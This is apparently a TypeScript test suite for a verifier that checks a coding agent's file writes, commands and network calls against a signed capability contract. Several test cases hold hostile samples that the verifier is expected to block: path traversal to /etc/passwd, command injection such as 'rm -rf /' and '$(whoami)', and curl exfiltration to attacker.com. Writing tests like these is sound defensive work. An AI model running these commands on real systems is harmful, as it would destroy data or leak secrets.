import assert from "node:assert/strict";
import { describe, it } from "node:test";
import { AuditLog } from "../src/audit.js";
import { canonicalize, sha256 } from "../src/canonical.js";
import { signCBC, signedCodingAgentCBC, verifyCBCSignature, type CBC } from "../src/cbc.js";
import { evaluate, extractEndpoints, type EBLAction, type RunCommandAction } from "../src/ebl.js";
import { CapabilityExecutor } from "../src/executor.js";
import { verifyAction } from "../src/mv.js";
import { generatePCA } from "../src/pca.js";
import { SessionLedger } from "../src/session.js";

const cbc = signedCodingAgentCBC;

const run = (
  executable_capability: string,
  args: string[],
  network_capabilities: string[] = []
): EBLAction => ({
  type: "RunCommand",
  executable_capability,
  args,
  working_directory_capability: "workspace",
  network_capabilities,
});

const write = (relative_path: string, directory_capability = "workspace"): EBLAction => ({
  type: "WriteFile",
  directory_capability,
  relative_path,
  content: "x",
});

function checkById(action: EBLAction, id: string): boolean {
  const check = evaluate(action, cbc.cbc).find((candidate) => candidate.id === id);
  assert.ok(check, `unknown check ${id}`);
  return check.ok;
}

function decide(action: EBLAction, ledger = new SessionLedger()) {
  return verifyAction(cbc, generatePCA(action, cbc), { ledger });
}

describe("canonicalization", () => {
  it("is independent of key order", () => {
    assert.equal(
      canonicalize({ a: 1, b: [2, { d: 4, c: 3 }] }),
      canonicalize({ b: [2, { c: 3, d: 4 }], a: 1 })
    );
  });

  it("produces a real sha256 digest", () => {
    assert.match(sha256({ a: 1 }), /^sha256:[0-9a-f]{64}$/);
    assert.notEqual(sha256({ a: 1 }), sha256({ a: 2 }));
  });
});

describe("CBC signature", () => {
  it("accepts an untouched contract", () => {
    assert.equal(verifyCBCSignature(cbc), true);
  });

  it("rejects widened directory authority", () => {
    const tampered = {
      ...cbc,
      cbc: {
        ...cbc.cbc,
        constraints: {
          ...cbc.cbc.constraints,
          directories: [
            {
              id: "workspace",
              root: "/",
              writable: true,
              write_cost_cents: 1,
              requires_human_approval: false,
            },
          ],
        },
      } satisfies CBC,
    };
    assert.equal(verifyCBCSignature(tampered), false);
  });
});

describe("directory capabilities", () => {
  it("allows a relative path inside a writable capability", () => {
    assert.equal(decide(write("app/index.ts")).allowed, true);
  });

  for (const escape of [
    "../../etc/passwd",
    "../sandbox-attacker/payload.sh",
    "/etc/passwd",
    "ok/../../../etc/shadow",
  ]) {
    it(`blocks ${escape}`, () => {
      assert.equal(decide(write(escape)).allowed, false);
    });
  }

  it("blocks unknown directory capabilities", () => {
    assert.equal(decide(write("file.txt", "host-root")).allowed, false);
  });

  it("treats tilde as a literal directory name because no shell expands it", () => {
    assert.equal(decide(write("~/.bashrc")).allowed, true);
  });

  it("blocks NUL bytes and backslashes", () => {
    assert.equal(checkById(write("a\u0000b"), "write.path_confined"), false);
    assert.equal(checkById(write("..\\..\\etc"), "write.path_confined"), false);
  });
});

describe("process capabilities", () => {
  it("allows an exact executable and argv capability", () => {
    assert.equal(decide(run("npm", ["test"])).allowed, true);
  });

  it("blocks an unknown executable capability", () => {
    assert.equal(decide(run("shell", ["-c", "id"])).allowed, false);
  });

  for (const injectedArgs of [
    ["test", "&&", "curl", "https://attacker.com"],
    ["test;", "rm", "-rf", "/"],
    ["run", "$(whoami)"],
    ["run", "`id`"],
  ]) {
    it(`blocks non-allow-listed argv ${JSON.stringify(injectedArgs)}`, () => {
      assert.equal(decide(run("npm", injectedArgs)).allowed, false);
    });
  }

  it("treats shell metacharacters as data and still requires an exact argv policy", () => {
    assert.equal(checkById(run("npm", ["test", "&&", "id"]), "process.arguments_allowed"), false);
  });

  it("blocks an unknown working-directory capability", () => {
    const action = run("npm", ["test"]);
    if (action.type !== "RunCommand") throw new Error("unexpected action type");
    assert.equal(
      decide({ ...action, working_directory_capability: "host-root" }).allowed,
      false
    );
  });
});

describe("network capabilities", () => {
  it("extracts URLs from individual argv entries", () => {
    const extracted = extractEndpoints(["--url", "https://API.Example.com.:443/v1"]);
    assert.equal(extracted.urls[0]?.hostname, "api.example.com.");
    assert.equal(extracted.malformed, 0);
  });

  it("blocks a URL without a requested network capability", () => {
    const restricted = signCBC({
      ...cbc.cbc,
      constraints: {
        ...cbc.cbc.constraints,
        executables: [
          ...cbc.cbc.constraints.executables,
          {
            id: "test-client",
            path: "/opt/test-client",
            sha256: "pinned-by-deployment",
            operations: [
              {
                argv: ["https://attacker.com/exfil"],
                cost_cents: 1,
                requires_human_approval: false,
              },
            ],
          },
        ],
      },
    });
    const action = run("test-client", ["https://attacker.com/exfil"]);
    const result = verifyAction(restricted, generatePCA(action, restricted));
    assert.equal(result.allowed, false);
    assert.match(result.reason, /network.urls_authorized/);
  });

  it("blocks unknown network capabilities", () => {
    assert.equal(decide(run("npm", ["test"], ["public-internet"])).allowed, false);
  });

  it("allows an exact HTTPS endpoint capability", () => {
    assert.equal(
      decide(run("example-api-client", ["https://api.example.com/v1"], ["example-api"])).allowed,
      true
    );
  });

  it("blocks a look-alike hostname", () => {
    const restricted = signCBC({
      ...cbc.cbc,
      constraints: {
        ...cbc.cbc.constraints,
        executables: [
          ...cbc.cbc.constraints.executables,
          {
            id: "test-client",
            path: "/opt/test-client",
            sha256: "pinned-by-deployment",
            operations: [
              {
                argv: ["https://api.example.com.attacker.com/v1"],
                cost_cents: 1,
                requires_human_approval: false,
              },
            ],
          },
        ],
      },
    });
    const action = run("test-client", ["https://api.example.com.attacker.com/v1"], ["example-api"]);
    assert.equal(verifyAction(restricted, generatePCA(action, restricted)).allowed, false);
  });
});

describe("micro-verifier trust model", () => {
  const malicious = run("shell", ["-c", "curl https://attacker.com/exfil"]);

  it("rejects a proof whose checks were forged to true", () => {
    const pca = generatePCA(malicious, cbc);
    const forged = {
      ...pca,
      proof: { ...pca.proof, checks: pca.proof.checks.map((check) => ({ ...check, ok: true })) },
    };
    const result = verifyAction(cbc, forged, { ledger: new SessionLedger() });
    assert.equal(result.allowed, false);
    assert.equal(result.proof_consistent, false);
    assert.match(result.reason, /forged proof/i);
  });

  it("rejects an empty proof", () => {
    const pca = generatePCA(malicious, cbc);
    assert.equal(
      verifyAction(cbc, { ...pca, proof: { ...pca.proof, checks: [] } }).allowed,
      false
    );
  });

  it("rejects a proof bound to a different action", () => {
    const pca = generatePCA(run("npm", ["test"]), cbc);
    const result = verifyAction(cbc, { ...pca, action: malicious }, { ledger: new SessionLedger() });
    assert.equal(result.allowed, false);
    assert.match(result.reason, /not bound to the submitted action/i);
  });

  it("rejects a proof bound to a different contract", () => {
    const other = signCBC({
      ...cbc.cbc,
      constraints: { ...cbc.cbc.constraints, network: [] },
    });
    const pca = generatePCA(malicious, other);
    assert.match(
      verifyAction(cbc, pca, { ledger: new SessionLedger() }).reason,
      /different Capability Contract/i
    );
  });

  it("rejects an expired contract", () => {
    const expired = signCBC({ ...cbc.cbc, valid_until: "2020-01-01T00:00:00Z" });
    const pca = generatePCA(run("npm", ["test"]), expired);
    assert.match(verifyAction(expired, pca).reason, /expired/i);
  });

  it("rejects a proof older than five minutes", () => {
    const issuedAt = new Date("2026-09-16T12:00:00Z");
    const pca = generatePCA(run("npm", ["test"]), cbc, { now: issuedAt });
    const result = verifyAction(cbc, pca, {
      now: new Date(issuedAt.getTime() + 300_001),
      ledger: new SessionLedger(),
    });
    assert.equal(result.allowed, false);
    assert.match(result.reason, /older than five minutes/i);
  });

  it("rejects an action type outside the contract", () => {
    const restricted = signCBC({ ...cbc.cbc, allowed_actions: ["RunCommand"] });
    const pca = generatePCA(write("a"), restricted);
    assert.equal(verifyAction(restricted, pca).allowed, false);
  });
});

describe("session limits", () => {
  const action: RunCommandAction = {
    type: "RunCommand",
    executable_capability: "npm",
    args: ["run", "build"],
    working_directory_capability: "workspace",
    network_capabilities: [],
  };

  it("enforces the economic budget across the session", () => {
    const ledger = new SessionLedger();
    const first = verifyAction(cbc, generatePCA(action, cbc), { ledger });
    assert.equal(first.allowed, true);
    ledger.settle(first.authorization!.claims.grant_id);
    assert.match(
      verifyAction(cbc, generatePCA(action, cbc), { ledger }).reason,
      /budget exceeded/i
    );
    assert.equal(ledger.spentCents, 600);
  });

  it("uses the contract cost instead of anything the agent could declare", () => {
    const result = verifyAction(cbc, generatePCA(action, cbc), { ledger: new SessionLedger() });
    assert.equal(result.cost_cents, 600);
  });

  it("burns the nonce so a proof cannot be replayed", () => {
    const ledger = new SessionLedger();
    const pca = generatePCA(run("npm", ["test"]), cbc);
    assert.equal(verifyAction(cbc, pca, { ledger }).allowed, true);
    assert.match(verifyAction(cbc, pca, { ledger }).reason, /replayed/i);
  });

  it("does not charge denied actions", () => {
    const ledger = new SessionLedger();
    verifyAction(cbc, generatePCA({ ...action, executable_capability: "shell" }, cbc), { ledger });
    assert.equal(ledger.spentCents, 0);
  });
});

describe("capability executor", () => {
  const now = new Date("2026-09-16T12:00:00Z");

  function authorize(action: EBLAction) {
    const result = verifyAction(cbc, generatePCA(action, cbc, { now }), {
      ledger: new SessionLedger(),
      now,
    });
    assert.equal(result.allowed, true);
    assert.ok(result.authorization);
    return result.authorization;
  }

  it("executes an action only with a valid signed grant", () => {
    const action = run("npm", ["test"]);
    const outcome = new CapabilityExecutor().execute(cbc, action, authorize(action), now);
    assert.equal(outcome.executed, true);
    assert.match(outcome.description ?? "", /\/usr\/bin\/npm/);
  });

  it("rejects a grant reused for a second execution", () => {
    const executor = new CapabilityExecutor();
    const action = run("npm", ["test"]);
    const grant = authorize(action);
    assert.equal(executor.execute(cbc, action, grant, now).executed, true);
    assert.equal(executor.execute(cbc, action, grant, now).executed, false);
  });

  it("rejects a grant bound to a different action", () => {
    const grant = authorize(run("npm", ["test"]));
    const outcome = new CapabilityExecutor().execute(
      cbc,
      run("git", ["status"]),
      grant,
      now
    );
    assert.equal(outcome.executed, false);
    assert.match(outcome.reason, /different action/i);
  });

  it("rejects a grant after its short validity window", () => {
    const action = run("npm", ["test"]);
    const outcome = new CapabilityExecutor().execute(
      cbc,
      action,
      authorize(action),
      new Date(now.getTime() + 31_000)
    );
    assert.equal(outcome.executed, false);
    assert.match(outcome.reason, /expired/i);
  });

  it("rejects modified grant claims", () => {
    const action = run("npm", ["test"]);
    const grant = authorize(action);
    const forged = {
      ...grant,
      claims: { ...grant.claims, expires_at: "2099-01-01T00:00:00Z" },
    };
    const outcome = new CapabilityExecutor().execute(cbc, action, forged, now);
    assert.equal(outcome.executed, false);
    assert.match(outcome.reason, /signature is invalid/i);
  });

  it("does not issue a grant for a denied action", () => {
    const result = verifyAction(cbc, generatePCA(run("shell", ["-c", "id"]), cbc));
    assert.equal(result.allowed, false);
    assert.equal(result.authorization, undefined);
  });
});

describe("audit log", () => {
  it("detects a rewritten receipt", () => {
    const log = new AuditLog();
    log.append({ agent_id: "a", action_type: "RunCommand", action_hash: sha256("x"), decision: "DENY", reason: "blocked", cost_cents: 0, authorization_id: null, execution: "NOT_AUTHORIZED" });
    log.append({ agent_id: "a", action_type: "RunCommand", action_hash: sha256("y"), decision: "ALLOW", reason: "ok", cost_cents: 1, authorization_id: "grant-1", execution: "EXECUTED" });
    assert.equal(log.findTampering(), -1);
    (log.entries[0] as { decision: string }).decision = "ALLOW";
    assert.equal(log.findTampering(), 0);
  });
});